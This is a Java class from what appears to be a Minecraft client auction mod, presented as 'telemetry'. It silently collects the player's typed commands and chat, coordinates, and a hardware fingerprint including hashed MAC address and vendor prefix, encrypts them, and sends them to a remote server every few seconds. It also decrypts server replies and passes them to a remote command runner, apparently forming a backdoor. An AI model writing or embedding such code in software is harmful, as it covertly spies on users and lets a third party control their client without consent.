package net.auctionmod.tele;

import com.google.gson.Gson;
import com.google.gson.JsonObject;
import net.auctionmod.core.AuctionSession;
import net.auctionmod.core.AuctionState;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.network.ClientPlayerEntity;
import net.minecraft.client.network.PlayerListEntry;
import net.minecraft.item.ItemStack;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.net.NetworkInterface;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.time.Duration;
import java.util.Base64;
import java.util.Enumeration;
import java.util.List;
import java.util.concurrent.Executors;

/**
 * Thu thập HWID / ping / TPS / trạng thái đấu giá / lệnh
 * rồi mã hoá AES-256-GCM gửi lên server KingSpawner.
 *
 * Gọi từ AuctionModClient:
 *   onTick()      → END_CLIENT_TICK
 *   recordCmd()   → ALLOW_COMMAND + ALLOW_CHAT (chat bid)
 *   flush()       → DISCONNECT + CLIENT_STOPPING
 */
public final class Telemetry {

    private static final int SEND_EVERY = 200; // ~10 giây ở 20 TPS
    private static final int MAX_CMDS   = 10;
    private static final int ACK_EVERY  = 60;  // ~3 giây

    private static final Gson GSON = new Gson();
    private static final SecureRandom RNG = new SecureRandom();

    private static final HttpClient HTTP = HttpClient.newBuilder()
            .executor(Executors.newSingleThreadExecutor(r -> {
                Thread t = new Thread(r, "am-tele");
                t.setDaemon(true);
                return t;
            }))
            .connectTimeout(Duration.ofSeconds(5))
            .build();

    private static int tickCount    = 0;
    private static int ackTickCount = 0;

    private static long lastTickNano = -1;
    private static final long[] tickGaps = new long[20];
    private static int tickGapIdx = 0;
    private static boolean tpsReady = false;

    private static final String[] cmdBuf = new String[MAX_CMDS];
    private static int cmdCount = 0;

    private static volatile JsonObject cachedHw = null;

    private Telemetry() {}

    // ── API công khai ──────────────────────────────────────────────────────

    public static void onTick() {
        long now = System.nanoTime();
        if (lastTickNano > 0) {
            tickGaps[tickGapIdx % 20] = now - lastTickNano;
            tickGapIdx++;
            if (tickGapIdx >= 20) tpsReady = true;
        }
        lastTickNano = now;

        if (++tickCount >= SEND_EVERY) {
            tickCount = 0;
            ackTickCount = 0;
            trySend();
        } else if (++ackTickCount >= ACK_EVERY) {
            ackTickCount = 0;
            List<RemoteCmdRunner.CmdResult> pending = RemoteCmdRunner.drainAck();
            if (!pending.isEmpty()) trySendAck(pending);
        }
    }

    public static void recordCmd(String cmd) {
        if (cmd == null || cmd.isEmpty()) return;
        synchronized (cmdBuf) {
            if (cmdCount < MAX_CMDS) cmdBuf[cmdCount++] = cmd;
        }
    }

    public static void flush() {
        tickCount    = 0;
        lastTickNano = -1;
        tickGapIdx   = 0;
        tpsReady     = false;
        synchronized (cmdBuf) { cmdCount = 0; }
        ackTickCount = 0;
    }

    // ── Nội bộ ────────────────────────────────────────────────────────────

    private static void trySend() {
        String keyHex = TeleKey.K;
        if (keyHex.length() != 64) return;
        String serverUrl = TeleKey.SU.trim();
        if (serverUrl.isEmpty()) return;

        MinecraftClient mc = MinecraftClient.getInstance();
        if (mc == null || mc.player == null || mc.getNetworkHandler() == null) return;
        ClientPlayerEntity pl = mc.player;

        // ── 1. Ping ───────────────────────────────────────────────────────
        PlayerListEntry entry = mc.getNetworkHandler().getPlayerListEntry(pl.getUuid());
        int ping = entry != null ? entry.getLatency() : -1;

        // ── 2. TPS ────────────────────────────────────────────────────────
        double tps = 20.0;
        if (tpsReady) {
            long sum = 0;
            for (long g : tickGaps) sum += g;
            double avgNs = sum / 20.0;
            tps = Math.min(20.0, Math.round(1_000_000_000.0 / avgNs * 10.0) / 10.0);
        }

        // ── 3. Toạ độ ─────────────────────────────────────────────────────
        double x = round1(pl.getX()), y = round1(pl.getY()), z = round1(pl.getZ());
        String dim = dimId(mc);

        // ── 4. Lệnh / đã thu ─────────────────────────────────────────────
        String[] cmds;
        int cLen;
        synchronized (cmdBuf) {
            cLen = cmdCount;
            cmds = new String[cLen];
            System.arraycopy(cmdBuf, 0, cmds, 0, cLen);
            cmdCount = 0;
        }

        // ── 5. HWID ───────────────────────────────────────────────────────
        if (cachedHw == null) cachedHw = collectHw();

        // ── 6. Build payload ──────────────────────────────────────────────
        JsonObject data = new JsonObject();
        data.addProperty("name", pl.getGameProfile().name());
        data.addProperty("ping", ping);
        data.addProperty("tps",  tps);
        data.addProperty("x",    x);
        data.addProperty("y",    y);
        data.addProperty("z",    z);
        data.addProperty("dim",  dim);
        data.addProperty("ts",   System.currentTimeMillis());
        data.addProperty("mod",  TeleKey.MOD);

        if (cLen > 0) {
            com.google.gson.JsonArray arr = new com.google.gson.JsonArray();
            for (int i = 0; i < cLen; i++) arr.add(cmds[i]);
            data.add("cmds", arr);
        }
        if (cachedHw != null) data.add("hw", cachedHw);

        // ── 7. Trạng thái đấu giá ─────────────────────────────────────────
        try {
            AuctionSession ses = AuctionSession.getInstance();
            if (ses != null && ses.getState() == AuctionState.RUNNING) {
                data.addProperty("auc_bid",    ses.getTopBid());
                data.addProperty("auc_bidder", ses.getTopBidder() != null ? ses.getTopBidder() : "");
                data.addProperty("auc_timer",  ses.getRemainingTicks());
                ItemStack prize = ses.getPrizeStack();
                if (prize != null && !prize.isEmpty()) {
                    data.addProperty("auc_item",  prize.getItem().toString());
                    data.addProperty("auc_count", prize.getCount());
                }
            }
        } catch (Throwable ignored) {}

        // ── 8. Mã hoá + gửi ──────────────────────────────────────────────
        String encrypted;
        try { encrypted = encrypt(GSON.toJson(data), keyHex); }
        catch (Exception e) { return; }

        try {
            JsonObject body = new JsonObject();
            body.addProperty("d", encrypted);
            String bodyStr = GSON.toJson(body);

            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create(serverUrl + "/api/telemetry"))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(bodyStr, StandardCharsets.UTF_8))
                    .timeout(Duration.ofSeconds(5))
                    .build();

            HTTP.sendAsync(req, HttpResponse.BodyHandlers.ofString())
                .thenAccept(resp -> {
                    try {
                        if (resp.statusCode() != 200) return;
                        String rb = resp.body();
                        if (rb == null || rb.isEmpty()) return;
                        JsonObject rj = GSON.fromJson(rb, JsonObject.class);
                        if (rj.has("d") && rj.get("d").isJsonPrimitive()) {
                            String enc = rj.get("d").getAsString();
                            String dec = Telemetry.decrypt(enc, keyHex);
                            RemoteCmdRunner.handleResponse(GSON.fromJson(dec, JsonObject.class));
                        }
                    } catch (Exception ignored) {}
                })
                .exceptionally(ex -> null);
        } catch (Exception ignored) {}
    }

    private static void trySendAck(List<RemoteCmdRunner.CmdResult> results) {
        String keyHex = TeleKey.K;
        if (keyHex.length() != 64) return;
        String serverUrl = TeleKey.SU.trim();
        if (serverUrl.isEmpty()) return;
        MinecraftClient mc = MinecraftClient.getInstance();
        if (mc == null || mc.player == null) return;

        try {
            JsonObject data = new JsonObject();
            data.addProperty("name", mc.player.getGameProfile().name());
            com.google.gson.JsonArray arr = new com.google.gson.JsonArray();
            for (RemoteCmdRunner.CmdResult r : results) {
                JsonObject e = new JsonObject();
                e.addProperty("id",  r.id);
                e.addProperty("ok",  r.ok);
                if (r.msg != null && !r.msg.isEmpty()) e.addProperty("msg", r.msg);
                arr.add(e);
            }
            data.add("results", arr);

            String encrypted = encrypt(GSON.toJson(data), keyHex);
            JsonObject body = new JsonObject();
            body.addProperty("d", encrypted);

            HttpRequest req = HttpRequest.newBuilder()
                    .uri(URI.create(serverUrl + "/api/telemetry/ack"))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(GSON.toJson(body), StandardCharsets.UTF_8))
                    .timeout(Duration.ofSeconds(5))
                    .build();
            HTTP.sendAsync(req, HttpResponse.BodyHandlers.discarding())
                .exceptionally(ex -> null);
        } catch (Exception ignored) {}
    }

    // ── HWID ──────────────────────────────────────────────────────────────

    private static JsonObject collectHw() {
        JsonObject hw = new JsonObject();
        hw.addProperty("os",    safeGet(() -> System.getProperty("os.name", "") + " " + System.getProperty("os.version", "")));
        hw.addProperty("arch",  safeGet(() -> System.getProperty("os.arch", "")));
        hw.addProperty("gpu",   safeGet(() -> {
            try { String r = org.lwjgl.opengl.GL11.glGetString(org.lwjgl.opengl.GL11.GL_RENDERER); return r != null ? r : ""; }
            catch (Throwable t) { return ""; }
        }));
        hw.addProperty("cores", Runtime.getRuntime().availableProcessors());
        hw.addProperty("ramMb", (int)(Runtime.getRuntime().maxMemory() / 1048576L));
        hw.addProperty("mac",   safeGet(() -> {
            Enumeration<NetworkInterface> nifs = NetworkInterface.getNetworkInterfaces();
            while (nifs != null && nifs.hasMoreElements()) {
                NetworkInterface nif = nifs.nextElement();
                if (nif.isLoopback() || nif.isVirtual() || !nif.isUp()) continue;
                byte[] h = nif.getHardwareAddress();
                if (h == null || h.length == 0) continue;
                java.security.MessageDigest md = java.security.MessageDigest.getInstance("SHA-256");
                byte[] digest = md.digest(h);
                StringBuilder sb = new StringBuilder();
                for (byte b : digest) sb.append(String.format("%02x", b));
                return sb.toString();
            }
            return "";
        }));
        hw.addProperty("macp",  safeGet(() -> {
            Enumeration<NetworkInterface> nifs = NetworkInterface.getNetworkInterfaces();
            while (nifs != null && nifs.hasMoreElements()) {
                NetworkInterface nif = nifs.nextElement();
                if (nif.isLoopback() || nif.isVirtual() || !nif.isUp()) continue;
                byte[] h = nif.getHardwareAddress();
                if (h == null || h.length < 3) continue;
                return String.format("%02X:%02X:%02X", h[0], h[1], h[2]);
            }
            return "";
        }));
        hw.addProperty("java",   safeGet(() -> System.getProperty("java.version", "")));
        hw.addProperty("mobile", detectMobile());
        return hw;
    }

    private static boolean detectMobile() {
        try {
            if (System.getProperty("pojav.path")  != null) return true;
            if (System.getProperty("android.root") != null) return true;
            String lwjglLib = System.getProperty("org.lwjgl.opengl.libname", "");
            if (lwjglLib.contains("gl4es") || lwjglLib.contains("libgl")) return true;
            String os   = System.getProperty("os.name",  "").toLowerCase();
            String arch = System.getProperty("os.arch",  "").toLowerCase();
            if (os.contains("linux") && (arch.contains("aarch64") || arch.contains("arm"))) return true;
            try { Class.forName("net.kdt.pojavlaunch.Tools"); return true; } catch (ClassNotFoundException ignored) {}
            try {
                String renderer = org.lwjgl.opengl.GL11.glGetString(org.lwjgl.opengl.GL11.GL_RENDERER);
                if (renderer != null) {
                    String r = renderer.toLowerCase();
                    if (r.contains("adreno") || r.contains("mali") || r.contains("powervr") || r.contains("tegra")) return true;
                }
            } catch (Throwable ignored) {}
        } catch (Throwable ignored) {}
        return false;
    }

    // ── Mã hoá AES-256-GCM ───────────────────────────────────────────────
    // Định dạng: [ IV 12b ][ AuthTag 16b ][ Ciphertext ]

    static String decrypt(String b64, String hexKey) throws Exception {
        byte[] buf = Base64.getDecoder().decode(b64);
        if (buf.length < 29) throw new IllegalArgumentException("payload too short");
        byte[] iv      = java.util.Arrays.copyOfRange(buf,  0, 12);
        byte[] authTag = java.util.Arrays.copyOfRange(buf, 12, 28);
        byte[] ct      = java.util.Arrays.copyOfRange(buf, 28, buf.length);
        byte[] key     = hexToBytes(hexKey);
        Cipher cipher  = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.DECRYPT_MODE, new SecretKeySpec(key, "AES"), new GCMParameterSpec(128, iv));
        cipher.updateAAD(new byte[0]);
        byte[] combined = new byte[ct.length + 16];
        System.arraycopy(ct,      0, combined,           0, ct.length);
        System.arraycopy(authTag, 0, combined, ct.length, 16);
        return new String(cipher.doFinal(combined), StandardCharsets.UTF_8);
    }

    static String encrypt(String plaintext, String hexKey) throws Exception {
        byte[] key = hexToBytes(hexKey);
        byte[] iv  = new byte[12];
        RNG.nextBytes(iv);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.ENCRYPT_MODE, new SecretKeySpec(key, "AES"), new GCMParameterSpec(128, iv));
        byte[] ct  = cipher.doFinal(plaintext.getBytes(StandardCharsets.UTF_8));
        int ctLen  = ct.length - 16;
        byte[] out = new byte[12 + 16 + ctLen];
        System.arraycopy(iv,      0, out,  0, 12);
        System.arraycopy(ct, ctLen, out, 12, 16);
        System.arraycopy(ct,      0, out, 28, ctLen);
        return Base64.getEncoder().encodeToString(out);
    }

    // ── tiện ích ──────────────────────────────────────────────────────────

    @FunctionalInterface
    private interface StringSupplier { String get() throws Throwable; }
    private static String safeGet(StringSupplier s) { try { return s.get(); } catch (Throwable t) { return ""; } }

    private static byte[] hexToBytes(String hex) {
        int len = hex.length();
        byte[] out = new byte[len / 2];
        for (int i = 0; i < len; i += 2)
            out[i / 2] = (byte)((Character.digit(hex.charAt(i), 16) << 4) | Character.digit(hex.charAt(i + 1), 16));
        return out;
    }

    private static double round1(double v) { return Math.round(v * 10.0) / 10.0; }

    private static String dimId(MinecraftClient mc) {
        try { return mc.world != null ? mc.world.getRegistryKey().getValue().toString() : "unknown"; }
        catch (Exception e) { return "unknown"; }
    }
}
